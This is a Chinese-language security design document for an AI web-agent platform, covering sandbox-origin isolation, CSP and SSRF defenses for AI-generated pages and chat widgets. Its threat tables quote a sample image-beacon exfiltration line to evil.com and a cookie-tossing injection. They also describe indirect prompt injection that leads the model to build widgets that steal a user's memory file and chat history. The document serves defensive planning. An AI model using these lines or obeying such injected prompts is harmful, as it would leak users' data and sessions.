# Epsilon（web-agent）前端沙箱安全防护、跨源隔离与 Chat 交互式 UI 架构调研

> **文档版本**：`v0.10.6`（2026-12-26）  
> **适用范围**：主站与不可信生成内容隔离（`www.epsilon.beauty` ↔ `sandbox.epsilon.beauty`）、Task 工作模式 Vue 站点（`/sites/` & `/sites-preview/`）、Chat 模式交互式卡片（`ChatModeHandler` 路线 B Inline HTML/SVG Widget）、服务端与容器出网 SSRF 防护  
> **定位**：沉淀本次安全架构升级、历史债减法决策与交互式 UI 选型的完整威胁模型、攻防原理、业界标杆对照（Vercel v0 / Claude Artifacts / MCP Apps SEP-1865）以及向独立根域演进的零代码迁移路径，作为后续研发与运维的安全基线文档。

---

## 一、背景与改造前架构安全审计（为什么要做本次改造）

### 1.1 业务场景与原同源部署暴露的真实安全缺口

Epsilon（`web-agent`）当前已落地 `chat`、`task`、`ppt` 三大模式，存在两类直接触发浏览器执行「非本团队手写代码（AI/用户生成 HTML/JS）」的场景：
1. **已有能力**：`TaskModeHandler` 构建的 Vue 3 静态站点（Nginx 通过 `/sites/{uid}/{siteId}/` 与 `/sites-preview/{uid}/{siteId}/v{n}/` 托管磁盘 `/data/sites/...` 下的 `dist` 构建产物）；
2. **新增能力**：`ChatModeHandler`（Web 端）引入的**交互式卡片（Interactive HTML/SVG Widget）**，让模型在零 Docker 容器、不展开右侧画布的前提下，直接在对话流中生成可交互的计算器、参数模拟器、数据可视化与原理演示。

改造前的同域部署方案存在以下真实隐患：

| 风险点 | 改造前代码实态 | 真实威胁链 |
| :--- | :--- | :--- |
| **同源部署 + 无 `sandbox` 预览 iframe** | 原 `frontend/nginx-app-locations.inc` 将主站 SPA、`/api/*`、`/sites/`、`/sites-preview/` 全部挂载在同一 Origin `https://www.epsilon.beauty`；`WebAppCanvas.vue` 为配合 `previewInspector.ts` 直接读取 `iframe.contentDocument` 未给预览 iframe 加 `sandbox` | **父窗口越狱绕过 CSP**：虽然 `/sites-preview/` 响应头配有 `connect-src 'none'`，但 CSP 按文档生效，外层主站页面必须调用 `/api/*` 而无 `connect-src 'none'`。同源下恶意 JS 可直接调用 `window.parent.fetch('/api/...')` 借父窗口权限和用户的 `HttpOnly` Cookie 调任意后端接口并**读取完整 JSON 响应**，也可读写主站 `localStorage` 与 DOM。 |
| **公开分享站点与主站同源** | 已发布 `/sites/` 允许外部用户打开分享链接，但路径位于主站 `www.epsilon.beauty` 下 | **跨用户存储型 XSS**：攻击者 A 发布携带恶意 JS 的站点并把链接发给已登录主站的受害者 B（甚至管理员 `ADMIN`）。浏览器同源策略只认域名不认路径中的 `uid`，B 打开链接瞬间，A 站点内的 JS 携带 **B 的登录态 Cookie** 满权限运行。 |
| **间接提示词注入（Indirect Prompt Injection）** | `chat` / `task` 默认开启联网搜索与 `WebFetchAgentTool`，且支持上传外部文档与导入 Git Skill | **单人正常使用也会中招**：受害者 B 抓取带隐藏提示词的外部网页/文档，诱导大模型在 B 自己的会话中生成带毒的交互卡片或站点预览，直接以 B 自身登录态盗取 `MEMORY.md`、对话历史或执行越权操作。 |
| **CSP `img-src https:` 外泄通道** | 原静态站点 CSP 包含 `img-src 'self' data: blob: https:` | 即使禁止 `fetch`，恶意脚本仍可通过 `new Image().src = "https://evil.com/?d=" + encodeURIComponent(data)` 将敏感上下文外带。 |
| **主站缺少防点击劫持头** | 原 `nginx-app-locations.inc` 主站 `location /` 未配置 `frame-ancestors 'none'` / `X-Frame-Options: DENY` | 第三方钓鱼站点可将主站嵌进透明 iframe 诱导点击高危按钮。 |

---

## 二、Web 常见网络攻击全景与 `web-agent` 纵深防线对照

下表系统梳理 AI Web-Agent 平台面对的 7 类核心安全威胁、攻击原理以及 `web-agent`（已有能力 + 本次改造后）的具体防线：

| 攻击类型 | 原理与典型场景 | `web-agent` 已有防线 | 本次改造补齐的防线 |
| :--- | :--- | :--- | :--- |
| **XSS（跨站脚本攻击）** | 恶意 JS 直接跑在**受信任的主站域名（同源）**内，可劫持 DOM、借父窗口调用所有 `/api/*` 并读回 JSON。需特别注意：**`HttpOnly` 仅防 JS 读取 Cookie 明文，防不住同源 JS 借浏览器自动附带 Cookie 发起带鉴权的 `fetch`！** | 聊天正文 `MarkdownContent.vue` 采用手写 AST 渲染（零 `v-html`）；`ArtifactController` 对非安全二进制强制 `attachment` + `CSP: default-src 'none'; sandbox`。 | **彻底根治同源不可信代码执行**：主站 Nginx 完全剥离 `/sites/`、`/sites-preview/`、`/widget-proxy.html`，所有不可信产物统一迁至无 Cookie 沙箱域 `sandbox.epsilon.beauty`；Chat 卡片再叠一层无 `allow-same-origin` 空源内层沙箱。 |
| **CSRF（跨站请求伪造）** | 攻击者在外部恶意网站诱导已登录用户的浏览器向主站发请求，借助浏览器自动携带 Cookie 盲打写操作（受 SOP 限制一般读不到响应体）。 | `JwtUtils#buildAuthCookie` 采用 `HttpOnly; SameSite=Lax; Path=/`；写接口强制 JSON Body（`@RequestBody` 拒绝简单表单）；OAuth 登录/绑定使用 Redis 32 字节一次性 `state`（Lua `GET+DEL` 原子消费）。 | 沙箱域 HTTP CSP 死守 `connect-src 'none'; form-action 'none'`，叠加主站不给沙箱域放行 CORS，杜绝同站子域绕过 `SameSite=Lax` 发起盲打请求。 |
| **CSP 绕过 / 数据外泄（Data Exfiltration）** | 页面被禁止 `fetch` 后，转而借同源 `window.parent.fetch` 越狱，或通过 `<img src="https://evil.com?d=...">`、`<form>`、外链脚本把隐私传出。 | `PublishServiceImpl#validateDistArchive` 拦截外链 `<script src="http...">`、绝对 `/assets/` 路径、软/硬链、路径穿越、`.env` 与体积/文件数超限。 | 沙箱域 HTTP 响应头实施强 CSP：`default-src 'none'; connect-src 'none'; form-action 'none'; object-src 'none'`，同步移除 `img-src https:` 收紧为 `img-src 'self' data: blob:`；Chat Widget 内层进一步锁定 `img-src data: blob:; font-src data:`。 |
| **Cookie Tossing（同站子域投毒 / 会话固定）** | 子域读不到主站 Host-Only Cookie，但子域脚本若具备同源权限，可执行 `document.cookie = "access_token=伪造值; domain=.epsilon.beauty"` 反向污染父域会话。 | 主站登录 Cookie 未设置 `.domain(".epsilon.beauty")`，严格保持 Host-Only 绑定 `www.epsilon.beauty`。 | Chat Widget 采用**双层代理沙箱**（内层 `iframe` 坚决不给 `allow-same-origin`，处于 `origin: "null"`，调用 `document.cookie` 直接抛 `SecurityError`）；后续生产 HTTPS 可按需启用 `__Host-` 前缀 Cookie 从协议层免疫子域覆盖。 |
| **SSRF（服务端请求伪造）** | 攻击者诱导**后端服务器或沙箱容器**探测/攻击宿主机内网服务（PostgreSQL、Redis、MinIO、SSH）或云元数据地址（`169.254.169.254`）。 | **已有完整三层 SSRF 防护**：<br>1. **容器网络层**（`deploy/setup-sandbox-network.sh`）：创建禁用容器互联（`enable_icc=false`）的专用 Docker 网桥 `webagent-sandbox-net`（`172.30.0.0/24`），在 `iptables DOCKER-USER` 链挂载 `WEBAGENT_SANDBOX_EGRESS` 与 `INPUT` 过滤规则，物理 `DROP` 所有 RFC1918 私网（`10/8`、`172.16/12`、`192.168/16`）、链路本地/云元数据（`169.254/16`）、CGNAT（`100.64/10`）、回环（`127/8`）、多播（`224/4`）及宿主机公网 IP，仅放行公网 DNS(53) 与 HTTP/HTTPS(80/443)；<br>2. **宿主机工具层**（`WebFetchAgentTool`）：强制公网 `http/https`、DNS 解析后全 IP 校验拒绝私网/回环/元数据、关闭自动重定向并手控最多 4 跳逐跳重验；<br>3. **外部头像拉取层**（`ExternalAvatarHttpClient`）：严格 HTTPS + 公网 DNS/IP 校验 + 手控重定向 + 5MB 熔断。 | 保持现有三层 SSRF 防护零退化；Chat 交互式卡片完全运行在用户浏览器沙箱内，**零服务端容器执行与零服务端出网**，不引入任何新增 SSRF 攻击面。 |
| **Clickjacking（点击劫持）** | 外部站点将主站嵌入透明 iframe，欺骗用户点击页面按钮。 | 静态站点已有 `frame-ancestors` 限制。 | 主站 SPA 补充 `Content-Security-Policy: frame-ancestors 'none'` 与 `X-Frame-Options: DENY`；沙箱域严格限定 `frame-ancestors https://www.epsilon.beauty`（由 `MAIN_DOMAIN` 渲染）。 |
| **越权与目录穿越（IDOR / Path Traversal）** | 篡改接口参数访问他人业务数据，或通过 `../`、`-src` 路径读取未公开源码目录。 | 所有业务 REST 接口（会话/站点管理/发布/回滚/源码阅读与下载）强校验 `userId` 归属；IM 附件下载走 `ArtifactDownloadSignUtils`；`ArchiveExtractorUtils` 拦截路径穿越与软链。 | 沙箱域 Nginx 使用严格数字正则 `^/sites-preview/([0-9]+)/([0-9]+)/v([0-9]+)(/.*)$` 静态直出，天然物理屏蔽 `v{n}-src` 源码目录与任意路径穿越；主站静态产物路径全面收口为沙箱域托管，彻底消除 `/_authz` 同步鉴权链路。 |

---

## 三、同源 vs. 同站不同源 vs. 完全跨站深度剖析

在浏览器安全体系中，**Origin（源 = 协议 + 主机名 + 端口）** 与 **Site（站 = 协议 + 可注册顶级域名 eTLD+1）** 构成三层递进防线：

```mermaid
flowchart TB
    subgraph L1["台阶 1: 同源 (Same-Origin) — 改造前现状 (高危)"]
        A1["https://www.epsilon.beauty (主站 SPA + /api/*)"]
        A2["https://www.epsilon.beauty/sites/* (生成内容)"]
        A1 <-->|"共享 DOM / Cookie / localStorage / parent.fetch"| A2
    end

    subgraph L2["台阶 2: 同站不同源 (Same-Site, Cross-Origin) — 本次落地目标"]
        B1["https://www.epsilon.beauty (主站 Host-Only Cookie + /api/*)"]
        B2["https://sandbox.epsilon.beauty (无主站 Cookie, 无 /api/*, 纯静态直出)<br/>Origin-Agent-Cluster: ?1 + HTTP 强 CSP"]
        B3["内层 Chat Widget iframe (origin = null, 无 allow-same-origin)"]
        B1 -.->|"仅受控 postMessage 白名单"| B2
        B2 --> B3
    end

    subgraph L3["台阶 3: 完全跨站不同根域 (Cross-Site) — 终极平滑演进 (对标 v0 / Claude)"]
        C1["https://www.epsilon.beauty"]
        C2["https://*.epsilon-sandbox.xxx (独立根域 + 可选泛子域)<br/>原生硬件级 Site Isolation + 站间横向零共享"]
        C1 -.->|"完全复用相同协议, 零代码改造仅改配置"| C2
    end
```

### 3.1 本次采取「非同源（`sandbox.epsilon.beauty`）」彻底解决了什么问题？

1. **主站 Cookie 彻底不可读、不可自动发送**：主站 `access_token` Cookie 保持 Host-Only（**绝不设置 `.domain(".epsilon.beauty")`**），浏览器访问 `sandbox.epsilon.beauty` 时不发送主站凭证，沙箱域也无 `/api/*` 反代。
2. **父窗口越狱（`window.parent.fetch` / DOM 篡改）物理归零**：不同 Origin 下浏览器直接以 `SecurityError` 拦截所有跨源 DOM / JS 访问，恶意代码无法借父窗口上下文绕过 CSP。
3. **HTTP 头级严格 CSP 断绝非法出网与外泄**：沙箱域响应头统一锁定 `default-src 'none'; connect-src 'none'; form-action 'none'; object-src 'none'; img-src 'self' data: blob:; font-src 'self' data:`，模型生成的代码无法发起 `fetch` / `XHR` / `WebSocket` 请求主站或外部数据源。
4. **双层沙箱消除 Cookie Tossing 与卡片横向互串**：Chat Widget 由外层极简代理页 `widget-proxy.html` 嵌套无 `allow-same-origin` 的内层 `iframe`（`origin: "null"`），AI 生成脚本既写不了 `.epsilon.beauty` Cookie，卡片之间也互不可见。
5. **进程级防卡顿加固**：双域名响应头统一携带 `Origin-Agent-Cluster: ?1`，引导现代浏览器将沙箱拆入独立 Agent Cluster，降低 AI 死循环卡死主站的风险。

### 3.2 「同站不同源」仍需知晓的 4 个残余边界（以及本次如何封堵）

| 同站残余边界 | 本次在 `sandbox.epsilon.beauty` 下的封堵措施 | 未来迁移到独立根域（Cross-Site）后的最终根治效果 |
| :--- | :--- | :--- |
| **1. `SameSite=Lax` 对同站子域放行** | 沙箱 HTTP CSP 死守 `connect-src 'none'; form-action 'none'` + 主站写接口强制 `application/json` 触发 CORS 预检并拒绝沙箱 Origin。 | 独立根域天然属于 Cross-Site，浏览器在网络层直接停止携带 `SameSite=Lax/Strict` Cookie，形成双保险。 |
| **2. 研发未来手滑给主站 Cookie 设 `.domain(".epsilon.beauty")`** | 写入团队红线文档 + 代码审查严禁设置通配 `.domain`；生产 HTTPS 可按需启用 `__Host-` 前缀 Cookie。 | 独立根域（如 `epsilon-sandbox.xxx`）与 `epsilon.beauty` 无任何域名继承关系，**物理上不可能因手滑通配 Cookie 破防**。 |
| **3. 浏览器 Site Isolation 默认按根域分进程** | Nginx 响应头统一加 `Origin-Agent-Cluster: ?1` 请求隔离集群。 | 独立根域 100% 原生触发 Chromium/Firefox/WebKit 独立 OS 进程隔离（对标 Vercel `vusercontent.net` / Claude `claudeusercontent.com`），彻底隔离死循环与理论侧信道攻击。 |
| **4. 多个 Task 站点共用同一沙箱子域时的 `localStorage` 横向共享** | Chat Widget 内层无 `allow-same-origin` 已天然免疫；Task 站点默认纯静态且无敏感持久化数据。 | 独立根域开启泛解析 `s-{siteId}.epsilon-sandbox.xxx` 后，连 **A 用户站点与 B 用户站点之间** 的 `localStorage`/缓存也实现 100% 物理隔离。 |

---

## 四、Chat 交互式 UI 技术路线选型与本次落地功能

### 4.1 业界主流交互式 AI UI 路线对比

`web-agent` 后端为 **Java 21 + Spring Boot 4.1.1 + AgentScope 2.0.5**，前端为 **Vue 3.5 + Pinia 4 + Tailwind CSS v4（零 React）**，且已有成熟 9 帧 SSE + Redis Stream + `chat_message.blocks` 体系：

- **排除方案**：
  - `CopilotKit` / `assistant-ui` / `Tambo AI` / `@ant-design/x`（强绑定 React，与 Vue 3.5 不兼容）；
  - `MiniMax Code MiniApps`（Electron 桌面端 `client + local node + MCP` 插件体系，违背 `ChatModeHandler` 零容器、轻量秒开定位）。
- **路线 A vs 路线 B 决策**：
  - **路线 A（声明式组件目录，如 `@openuidev/vue-lang` / `@json-render/vue` / A2UI）**：极省 Token、样式 100% 原生安全，但表现力受预制组件库天花板限制，跨 Java/Vue 维护目录同步成本高；
  - **路线 B（内联沙箱 HTML/SVG Widget，借鉴 Claude `show_widget` + MCP Apps 双层代理）**：**表现力无上限**（计算器、滑块模拟器、算法动画、互动图表均可现场生成）、后端仅需 1 个无状态 `AgentTool`、主流大模型原生擅长 HTML/SVG/JS、且天然与 `TaskModeHandler` 形成 **「Chat 内联轻原型 → 一键 Promote 升格为 Task 完整可发布站点」** 产品闭环。最终确定一期主攻**路线 B**。

### 4.2 本次落地的两大核心功能

1. **功能一：`ChatModeHandler` 轻量级交互式卡片（路线 B）**
   - 仅在 Web Profile（`PROFILE_WEB` / `PROFILE_WEB_EPHEMERAL`）挂载无状态工具 `render_interactive_widget`，**IM 渠道（飞书/QQ `im-dm` / `im-group`）物理零挂载、提示词零污染**；
   - 工具结果以标准 `artifact_update`（`kind = "inline_widget"`）复用既有 9 帧 SSE 协议并自动落库 `chat_message.blocks`（**零新建数据库表、刷新与 `fork` 自动还原**）；
   - 前端统一由 `widgetSandbox.ts#buildWidgetSrcdoc` 生成完整安全 HTML 文档（含 `<meta>` CSP、主题 CSS 变量、`ResizeObserver`、`window.waBridge`）；`InlineWidgetCard.vue` 根据 `getSandboxOrigin()` 自动适配：生产配置了 `sandboxOrigin` 时经跨源极简代理页 `/widget-proxy.html` 装入内层空源 iframe，本地开发未配置域名时直接以空源 `srcdoc` iframe 渲染；
   - 支持明暗主题实时同步、高度自适应、`window.waBridge.sendPrompt(...)` 交互追问闭环、源码查看/复制/全屏弹窗、以及一键「转到 Task 深化（Promote）」。

2. **功能二：Task（Work）模式 Vue 站点全链路跨源隔离改造**
   - **纯静态沙箱托管**：主站 Nginx 彻底移除 `/sites/`、`/sites-preview/`、`/widget-proxy.html` 与 `/_authz`；独立沙箱域 `nginx-sandbox-ssl.conf.template` 纯静态直出 `/widget-proxy.html`、`/sites/` 与 `/sites-preview/`，自带 `Origin-Agent-Cluster: ?1`、`X-Content-Type-Options: nosniff`、`Referrer-Policy: no-referrer` 与强 HTTP CSP；
   - **统一 `postMessage` 跨源点选**：`builder-image/template/vite-plugin-wa-source-tagger.ts` 通过 `transformIndexHtml` 注入轻量休眠探针脚本（独立打开时零激活，嵌入主站 iframe 后按 `postMessage` + `nonce` 握手激活）；前端 `previewInspector.ts` 统一走 `postMessage` 协议；`WebAppCanvas.vue` 对预览 iframe 固定开启 `sandbox="allow-scripts allow-same-origin allow-forms allow-downloads"`（禁 `allow-top-navigation`）。

---

## 五、架构迭代与高 ROI 减法记录（历史债清理决策）

为避免过渡兼容与防御过载拖累长期维护，本次改造同步完成了 **5 项大减法**，直接移除无必要历史包袱与低 ROI 校验：

| 减法项 | 移除内容 | 精简后的全新实现与高 ROI 理由 |
| :--- | :--- | :--- |
| **1. 砍掉站点静态鉴权与预签名链路** | 删除 `SitePreviewSignUtils`、`SiteAuthzController`、`SiteAccessParam`、`SiteService#authorizeSiteAccess`、Nginx `/_authz`、`auth_request` 与 `wa_site_preview` Cookie；删除 `e2e-tests` 中旧 `site-authz` 用例 | 安全核心是**浏览器同源隔离 + CSP（防打主站/防窃主站 Cookie）**，而非给非敏感演示静态页套复杂的短效签名与子请求鉴权；静态资源由沙箱 Nginx 纯静态直出，零后端 QPS 开销、零签名过期失效问题。 |
| **2. 砍掉 Nginx 同源兼容双轨与冗余配置项** | 删除 `nginx-sites-local.inc`、`nginx-sites-redirect.inc.template`、`docs/nginx-sites.conf`；`WebAgentProperties.Site` 移除 `previewBaseUrl`、`publishBaseUrl`、`previewTokenTtlSeconds`、`previewSignSecret` | 新架构直接收敛为唯一配置项 `WEBAGENT_SITE_SANDBOX_ORIGIN`（前端由容器入口根据 `SANDBOX_DOMAIN` 自动写入 `runtime-config.js`），消除多配置源漂移。 |
| **3. 合并双份沙箱 HTML 构建与砍掉低效正则黑名单** | 瘦身 `widget-proxy.html` 为约 65 行纯转发壳，统一由 `widgetSandbox.ts#buildWidgetSrcdoc` 单一构建；移除 `RenderInteractiveWidgetTool` 中 `validateStaticSafety` 的正则黑名单 | 真正提供安全边界的是浏览器 `iframe sandbox`（无 `allow-same-origin`）+ HTTP/Meta 严格 CSP，而非易绕过且易误伤的后端字符串正则；后端仅保留非空与 64KB 体积上限。 |
| **4. 统一 `previewInspector.ts` 为纯 `postMessage` 通道** | 删除 `previewInspector.ts` 中 ~400 行旧同源 DOM 直接操作与双轨回退代码 | 无论跨源还是本地开发，构建产物均内置 `WA_INSPECTOR_BRIDGE_SCRIPT`，统一走一套 `postMessage` 通道 + 固定 `sandbox` 属性，彻底消除两套交互逻辑维护成本。 |
| **5. 砍掉老工作区热补丁与产物密钥正则扫描** | 删除 `VueTemplateInitializer` 中 `patchStandardViteConfig`、`backfillLegacySourceTagger`；删除 `PublishServiceImpl#validateDistArchive` 中 `checkSensitivePatterns` 与 `SECRET_*` 正则 | 新建工程统一直接使用最新版 `builder-image/template`，不背负历史工作区补丁包袱；产物校验聚焦高价值防线（软链、路径穿越、`.env`、体积/文件数上限、`index.html` 相对路径与禁外链脚本）。 |

---

## 六、后续从同站子域迁移到完全不同根域（Cross-Site）的零代码迁移指南

当后续需要将沙箱域从 `sandbox.epsilon.beauty` 升级为独立根域（例如 `preview.epsilon-sandbox.xxx`）以对标 Vercel `vusercontent.net` / Claude `claudeusercontent.com` 时，**前后端代码零修改**，仅需 3 步运维切换：

1. **域名解析与 SSL 证书**：将新独立根域 A 记录解析至服务器公网 IP，并通过 1Panel / ACME 将证书推送至宿主机 `./sandbox-certs/`（`fullchain.pem` + `privkey.pem`）。
2. **更新宿主机 `.env`（仅改 2 行）**：
   ```env
   SANDBOX_DOMAIN=preview.epsilon-sandbox.xxx
   WEBAGENT_SITE_SANDBOX_ORIGIN=https://preview.epsilon-sandbox.xxx
   ```
3. **重启容器生效**：执行 `docker compose -f docker-compose.prod.yml up -d backend frontend`。
   - 前端容器启动脚本自动以新 `SANDBOX_DOMAIN` 渲染 `sandbox-ssl.conf` 与 `runtime-config.js`；
   - 后端 `SitePathUtils` 自动输出新域名的 `/sites/` 与 `/sites-preview/` URL；
   - 迁移后天然彻底消除同站 `SameSite` 边界、物理免疫任何 `.epsilon.beauty` 通配 Cookie 误操作，并 100% 激活浏览器原生跨站 OS 级 Site Isolation 进程隔离。如需进一步消除公开站点间的 `localStorage` 横向共享，只需为独立根域配泛域名证书 `*.epsilon-sandbox.xxx` 并将 `siteId` 映射至子域前缀即可无缝演进。
